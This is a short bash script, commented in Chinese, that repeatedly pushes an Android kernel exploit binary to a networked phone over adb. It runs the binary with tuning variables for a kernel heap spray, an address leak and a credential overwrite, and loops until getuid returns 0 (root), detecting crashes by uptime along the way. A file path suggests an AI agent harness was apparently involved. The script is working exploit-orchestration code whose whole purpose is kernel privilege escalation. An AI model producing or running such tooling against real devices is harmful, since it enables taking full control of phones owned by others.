#!/bin/bash
# 单 MCAST 载体（CLEAN1：mirror@0x00 / X@0x30 prio200 / waiter@0x80 pc=cred+4 right=0）
ADB="adb -s 192.168.31.142:5555"; BIN=${BIN:-/data/deepseek_harness_projects/dsh-go-repos/tmp/root/bin/glf.p9}
ENVS="G12_TEXT_BASE=0xffffff8008080000 G12_LEAK_X8=1 G12_LEAK_VERIFY=1 G12_W_TIMEOUT_MS=2000 G12_W_TIMEOUT_ABS=1 G12_RQ_DELAY_MS=50 G12_CLEAN1=1 G12_FX4_VERIFY=1 G12_SPRAY_LOOP=3 G12_TRIG_N=1 G12_PARK_SPIN=1 G12_TASK_FROM_CUR=1 G12_R1ONLY=1 G12_R1_PC=0xdead0000000000cc G12_R1_RIGHT=0 G12_SKIP_TRIGGER=1 G12_SKIP_SLIDE=1 G12_MARK_SD=1"
wait_up(){ for i in $(seq 1 110); do timeout 8 $ADB connect 192.168.31.142:5555 >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); [ -n "$U" ] && { echo "$U"; return 0; }; sleep 7; done; return 1; }
for a in $(seq 1 ${N:-5}); do
  U0=$(wait_up) || { echo "[$a] no device"; break; }
  timeout 30 $ADB shell 'rm -f /sdcard/gl_marks.txt' >/dev/null 2>&1
  timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  echo "[$a] md5=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ'|cut -d' ' -f1|tr -d '\r')"
  timeout 240 $ADB shell "cd /data/local/tmp && $ENVS timeout 1500 ./glfZ root" 2>&1 | grep -aE "^\[x8\]" | head -1
  U1=$(timeout 6 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  M=$(timeout 15 $ADB shell 'cat /sdcard/gl_marks.txt 2>/dev/null' 2>/dev/null|tr -d '\r'|tr '\n' '|')
  R=$(echo "$M"|grep -o "rq1=[-0-9]*"|head -1); G=$(echo "$M"|grep -o "fx4 getuid=[0-9]*"|head -1)
  V="CRASH"; [ -n "$U1" ] && [ "$U1" -gt "$U0" ] 2>/dev/null && V="ALIVE"
  echo "[$a] $V ${R:-no-rq1} ${G:-no-getuid} tail=${M: -70}"
  case "$G" in "fx4 getuid=0") echo "[$a] *** CRITERION B ***"; break;; esac
  sleep 10
done
